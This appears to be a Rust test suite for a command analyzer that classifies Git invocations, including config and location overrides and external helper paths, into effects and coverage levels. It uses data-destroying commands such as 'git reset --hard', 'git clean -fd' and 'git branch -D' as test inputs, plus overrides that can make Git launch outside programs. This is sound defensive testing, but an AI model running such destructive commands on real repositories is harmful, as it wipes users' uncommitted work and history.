        ("example.unknown", "value", false, false),
    ] {
        for (subcommand, operands, observed) in [
            ("add", &["-A", "--", "fixture.txt"][..], observed),
            ("diff", &["--", "fixture.txt"][..], observed),
            ("grep", &["term", "--", "fixture.txt"][..], observed),
            ("log", &["-p", "--", "fixture.txt"][..], observed_history),
        ] {
            for (prefix, env) in [
                (vec!["-c".into(), format!("{key}={value}")], BTreeMap::new()),
                (
                    vec![format!("--config-env={key}=SETTING")],
                    BTreeMap::from([("SETTING".into(), value.into())]),
                ),
                (
                    vec![],
                    BTreeMap::from([
                        ("GIT_CONFIG_COUNT".into(), "1".into()),
                        ("GIT_CONFIG_KEY_0".into(), key.into()),
                        ("GIT_CONFIG_VALUE_0".into(), value.into()),
                    ]),
                ),
                (
                    vec![],
                    BTreeMap::from([(
                        "GIT_CONFIG_PARAMETERS".into(),
                        format!("'{key}'='{value}'"),
                    )]),
                ),
            ] {
                let argv = ["git".into()]
                    .into_iter()
                    .chain(prefix.clone())
                    .chain([subcommand.into()])
                    .chain(operands.iter().map(|word| (*word).into()))
                    .collect();
                let plan = Engine::new()
                    .analyze(&Subject::Exec {
                        argv,
                        cwd: Some("/w".into()),
                        context: HostContext {
                            env,
                            env_unset: BTreeSet::from(["GIT_LITERAL_PATHSPECS".into()]),
                            ..Default::default()
                        },
                    })
                    .unwrap();
                validate_plan(&plan).unwrap();
                assert_eq!(
                    plan.effects
                        .iter()
                        .any(|effect| effect.attributes.contains_key("content_selection")),
                    observed,
                    "{subcommand} {key}={value} via {prefix:?}"
                );
                // An unobserved selection never claims full coverage. A
                // setting that makes Git start a program, such as
                // `diff.external`, can lower it further: the program is
                // launched, and an unknown one covers nothing.
                let level = plan.coverage.level(&Domain::new("git"));
                assert!(
                    if observed {
                        level == Some(CoverageLevel::Full)
                    } else {
                        matches!(level, Some(CoverageLevel::Partial | CoverageLevel::None))
                    },
                    "{subcommand} {key}={value} via {prefix:?}: {level:?} {:?}",
                    plan.boundaries
                );
                if subcommand == "add" {
                    assert!(has_effect(&plan, "git.index_write", "/w"));
                    assert!(has_effect(&plan, "filesystem.read", "/w/fixture.txt"));
                } else {
                    assert!(has_effect(&plan, "git.read", "/w"));
                }
            }
        }
    }
}

/// Without a complete config decoding the observer must not claim a
/// filename selection, but a known index write survives the uncertainty.
#[test]
fn git_unresolved_configuration_retains_index_write() {
    // A known metadata key cannot change the selection even if its value
    // comes from an unread shell variable. An unread key is different.
    for (source, observed) in [
        (r#"read SETTING; git -c "user.name=$SETTING" add -A"#, true),
        (
            r#"read SETTING; git -c "core.quotePath=$SETTING" add -A"#,
            true,
        ),
        (
            r#"read SETTING; git --config-env=user.name=SETTING add -A"#,
            true,
        ),
        (
            r#"read SETTING; GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=user.name GIT_CONFIG_VALUE_0="$SETTING" git add -A"#,
            true,
        ),
        (r#"read SETTING; git -c "$SETTING" add -A"#, false),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: HostContext::default(),
            })
            .unwrap();
        validate_plan(&plan).unwrap();
        assert!(has_effect(&plan, "git.index_write", "/w"), "{source}");
        assert_eq!(
            attr(&plan, "git.read", "content_selection").is_some(),
            observed,
            "{source}: {:?}",
            plan.boundaries
        );
    }

    for env in [
        BTreeMap::from([("GIT_CONFIG_COUNT".into(), "17".into())]),
        BTreeMap::from([
            ("GIT_CONFIG_COUNT".into(), "2".into()),
            ("GIT_CONFIG_KEY_0".into(), "color.ui".into()),
            ("GIT_CONFIG_VALUE_0".into(), "false".into()),
        ]),
        BTreeMap::from([("GIT_CONFIG_PARAMETERS".into(), "unfinished".into())]),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: "git add -A".into(),
                cwd: Some("/w".into()),
                context: HostContext {
                    env,
                    ..Default::default()
                },
            })
            .unwrap();
        validate_plan(&plan).unwrap();
        assert!(has_effect(&plan, "git.index_write", "/w"));
        assert_eq!(attr(&plan, "git.read", "content_selection"), None);
        assert_eq!(
            plan.coverage.level(&Domain::new("git")),
            Some(CoverageLevel::Partial)
        );
    }
}

/// Location selectors and presentation settings must retain the filename
/// selection shared by staging and content-printing subcommands.
#[test]
fn git_content_selection_preserves_explicit_repository_locations() {
    for (verb, tail) in [
        ("add", &["-A"][..]),
        ("diff", &[][..]),
        ("grep", &["term"][..]),
    ] {
        for (prefix, env, expected) in [
            (vec!["-c", "color.ui=false"], vec![], vec![]),
            (
                vec!["--git-dir=metadata", "--work-tree=tree"],
                vec![],
                vec![
                    ("content_git_dir", "/w/metadata"),
                    ("content_work_tree", "/w/tree"),
                ],
            ),
            (
                vec![],
                vec![("GIT_DIR", "metadata"), ("GIT_WORK_TREE", "tree")],
                vec![
                    ("content_git_dir", "/w/metadata"),
                    ("content_work_tree", "/w/tree"),
                ],
            ),
            (
                vec![],
                vec![("GIT_INDEX_FILE", "index")],
                vec![
                    ("content_index_file", "index"),
                    ("content_discovery_directory", "/w"),
                ],
            ),
        ] {
            let mut argv = vec!["git"];
            argv.extend(prefix);
            argv.push(verb);
            argv.extend(tail);
            let plan = Engine::new()
                .analyze(&Subject::Exec {
                    argv: argv.into_iter().map(str::to_owned).collect(),
                    cwd: Some("/w".into()),
                    context: HostContext {
                        env: env
                            .into_iter()
                            .map(|(name, value)| (name.into(), value.into()))
                            .collect(),
                        ..Default::default()
                    },
                })
                .unwrap();
            validate_plan(&plan).unwrap();
            let read = plan
                .effects
                .iter()
                .find(|effect| {
                    effect.operation.as_str() == "git.read"
                        && effect.attributes.contains_key("content_selection")
                })
                .expect("filename selection");
            for (key, value) in expected {
                assert_eq!(
                    read.attributes.get(key),
                    Some(&AttrValue::String(value.into()))
                );
            }
        }
    }
}

/// A location override changes where Git acts, not which independent
/// operations the subcommand requests. Unknown selector values do not
/// establish an ordinary-repository state selection.
#[test]
fn git_state_locations_preserve_subcommand_effects() {
    for (subcommand, operation) in [
        (&["reset", "--hard"][..], "git.reset_request"),
        (&["restore", "tracked"][..], "git.worktree_discard_request"),
        (&["clean", "-fd"][..], "git.clean_request"),
        (&["branch", "-D", "topic"][..], "git.ref_delete_request"),
        (
            &["commit", "--amend", "--no-edit"][..],
            "git.history_rewrite_request",
        ),
    ] {
        for (options, env, expected) in [
            (
                vec![
                    "-C",
                    "sub",
                    "-C",
                    "..",
                    "--git-dir=metadata",
                    "--work-tree=tree",
                ],
                vec![],
                vec![
                    ("content_git_dir", "/w/metadata"),
                    ("content_work_tree", "/w/tree"),
                ],
            ),
            (
                vec![],
                vec![
                    ("GIT_DIR", "metadata"),
                    ("GIT_WORK_TREE", "tree"),
                    ("GIT_COMMON_DIR", "common"),
                    ("GIT_INDEX_FILE", "alternate"),
                ],
                vec![
                    ("content_git_dir", "/w/metadata"),
                    ("content_work_tree", "/w/tree"),
                    ("content_common_dir", "common"),
                    ("content_index_file", "alternate"),
                    ("content_discovery_directory", "/w"),
                ],
            ),
            (
                vec!["-C", "sub"],
                vec![("GIT_INDEX_FILE", "index"), ("GIT_COMMON_DIR", "/w/common")],
                vec![
                    ("content_index_file", "index"),
                    ("content_common_dir", "/w/common"),
                    ("content_discovery_directory", "/w/sub"),
                ],
            ),
            (
                vec!["--work-tree=tree"],
                vec![],
                vec![
                    ("content_work_tree", "/w/tree"),
                    ("content_discovery_directory", "/w"),
                ],
            ),
            (
                vec![],
                vec![("GIT_NAMESPACE", "fixture")],
                vec![("content_namespace", "fixture")],
            ),
            (
                vec!["--namespace=fixture"],
                vec![
                    ("GIT_CEILING_DIRECTORIES", "/w"),
                    ("GIT_DISCOVERY_ACROSS_FILESYSTEM", "true"),
                ],
                vec![
                    ("content_namespace", "fixture"),
                    ("content_ceiling_directories", "/w"),
                    ("content_discovery_across_filesystem", "true"),
                ],
            ),
        ] {
            let argv = ["git"]
                .into_iter()
                .chain(options)
                .chain(subcommand.iter().copied())
                .map(str::to_owned)
                .collect();
            let plan = Engine::new()
                .analyze(&Subject::Exec {
                    argv,
                    cwd: Some("/w".into()),
                    context: HostContext {
                        env: env
                            .into_iter()
                            .map(|(name, value)| (name.into(), value.into()))
                            .collect(),
                        ..Default::default()
                    },
                })
                .unwrap();
            validate_plan(&plan).unwrap();
            let request = plan
                .effects
                .iter()
                .find(|effect| effect.operation.as_str() == operation)
                .expect(operation);
            for (key, value) in expected {
                assert_eq!(
                    request.attributes.get(key),
                    Some(&AttrValue::String(value.into())),
                    "{subcommand:?}"
                );
            }
            assert_ne!(
                request.attributes.get("discard_state_override"),
                Some(&AttrValue::Bool(true)),
                "{subcommand:?}"
            );
        }
        let source = format!(
            "GIT_INDEX_FILE=\"$(unresolved-index)\" git {}",
            subcommand.join(" ")
        );
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source,
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        validate_plan(&plan).unwrap();
        assert_eq!(
            attr(&plan, operation, "git_repository_unknown"),
            Some(AttrValue::Bool(true))
        );
    }
    // A local builtin keeps its repository and known effects. Network
    // commands retain uncertainty about external helpers.
    for (argv, env, helper_gap) in [
        (
            vec!["git", "--exec-path=/fixture/helpers", "ls-files"],
            BTreeMap::new(),
            false,
        ),
        (
            vec!["git", "ls-files"],
            BTreeMap::from([("GIT_EXEC_PATH".into(), "/fixture/helpers".into())]),
            false,
        ),
        (
            vec!["git", "--exec-path=/fixture/helpers", "status"],
            BTreeMap::new(),
            true,
        ),
        (
            vec![
                "git",
                "--exec-path=/fixture/helpers",
                "worktree",
                "add",
                "tree",
            ],
            BTreeMap::new(),
            true,
        ),
        (
            vec![
                "git",
                "--exec-path=/fixture/helpers",
                "commit",
                "-m",
                "fixture",
            ],
            BTreeMap::new(),
            true,
        ),
        (
            vec!["git", "--exec-path=/fixture/helpers", "fetch", "origin"],
            BTreeMap::new(),
            true,
        ),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Exec {
                argv: argv.into_iter().map(str::to_owned).collect(),
                cwd: Some("/w".into()),
                context: HostContext {
                    env,
                    ..Default::default()
                },
            })
            .unwrap();
        validate_plan(&plan).unwrap();
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.attributes.get("git_repository_unknown")
                    == Some(&AttrValue::Bool(true)))
        );
        assert_eq!(
            plan.boundaries
                .iter()
                .any(|boundary| boundary.detail.as_deref()
                    == Some("Git's selected external helpers are not observed")),
            helper_gap
        );
    }
    for (argv, env) in [
        (vec!["git", "--no-replace-objects", "show"], BTreeMap::new()),
        (
            vec!["git", "show"],
            BTreeMap::from([("GIT_NO_REPLACE_OBJECTS".into(), "1".into())]),
        ),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Exec {
                argv: argv.into_iter().map(str::to_owned).collect(),
                cwd: Some("/w".into()),
                context: HostContext {
                    env,
                    ..Default::default()
                },
            })
            .unwrap();
        assert!(
            plan.effects
                .iter()
                .any(|effect| effect.operation.as_str() == "git.read"
                    && effect.attributes.get("content_no_replace_objects")
                        == Some(&AttrValue::Bool(true)))
        );
    }
    let changed_configuration = Engine::new()
        .analyze(&Subject::Shell {
            source: "GIT_CONFIG_GLOBAL=/fixture/other-config git restore tracked".into(),
            cwd: Some("/w".into()),
            context: Default::default(),
        })
        .unwrap();
    assert_eq!(
        attr(
            &changed_configuration,
            "git.worktree_discard_request",
            "discard_state_override"
        ),
        Some(AttrValue::Bool(true))
    );
    let no_replace = Engine::new()
        .analyze(&Subject::Exec {
            argv: ["git", "restore", "tracked"].map(str::to_owned).to_vec(),
            cwd: Some("/w".into()),
            context: HostContext {
                env: BTreeMap::from([("GIT_NO_REPLACE_OBJECTS".into(), "1".into())]),
                ..Default::default()
            },
        })
        .unwrap();
    assert_eq!(
        attr(
            &no_replace,
            "git.worktree_discard_request",
            "no_replace_objects"
        ),
        Some(AttrValue::Bool(true))
    );
}

/// Bare mode selects metadata, but a separately supplied worktree still
/// gives file operations their host paths. An ordinary bare read has no tree.
#[test]
fn bare_git_keeps_an_explicit_worktree() {
    for (options, env) in [
        (vec!["--bare", "--work-tree=/fixture/tree"], BTreeMap::new()),
        (
            vec!["--bare"],
            BTreeMap::from([("GIT_WORK_TREE".into(), "/fixture/tree".into())]),
        ),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Exec {
                argv: ["git"]
                    .into_iter()
                    .chain(options)
                    .chain(["add", ":/"])
                    .map(str::to_owned)
                    .collect(),
                cwd: Some("/fixture/admin".into()),
                context: HostContext {
                    env,
                    ..Default::default()
                },
            })
            .unwrap();
        validate_plan(&plan).unwrap();
        let write = plan
            .effects
            .iter()
            .find(|effect| effect.operation.as_str() == "git.index_write")
            .unwrap();
        assert!(matches!(&write.resource, ResourceExpr::Concrete {
            identity: ResourceIdentity::GitRepository { worktree: Some(worktree), git_dir: Some(git_dir), .. }
        } if matches!(&**worktree, ResourceExpr::Concrete { identity: ResourceIdentity::FsPath { path } } if path == "/fixture/tree")
            && matches!(&**git_dir, ResourceExpr::Concrete { identity: ResourceIdentity::FsPath { path } } if path == "/fixture/admin")));
        assert_eq!(
            write.attributes.get("content_work_tree"),
            Some(&AttrValue::String("/fixture/tree".into()))
        );
        assert_eq!(write.attributes.get("git_repository_unknown"), None);
        assert!(has_effect(&plan, "filesystem.read", "/fixture/tree"));
    }
    let plan = Engine::new()
        .analyze(&Subject::Exec {
            argv: ["git", "--bare", "show-ref"].map(str::to_owned).to_vec(),
            cwd: Some("/fixture/admin".into()),
            context: Default::default(),
        })
        .unwrap();
    assert!(
        plan.effects
            .iter()
            .any(|effect| effect.operation.as_str() == "git.read"
                && matches!(
                    &effect.resource,
                    ResourceExpr::Concrete {
                        identity: ResourceIdentity::GitRepository {
                            worktree: None,
                            git_dir: Some(_),
                            ..
                        }
                    }
                ))
    );
}
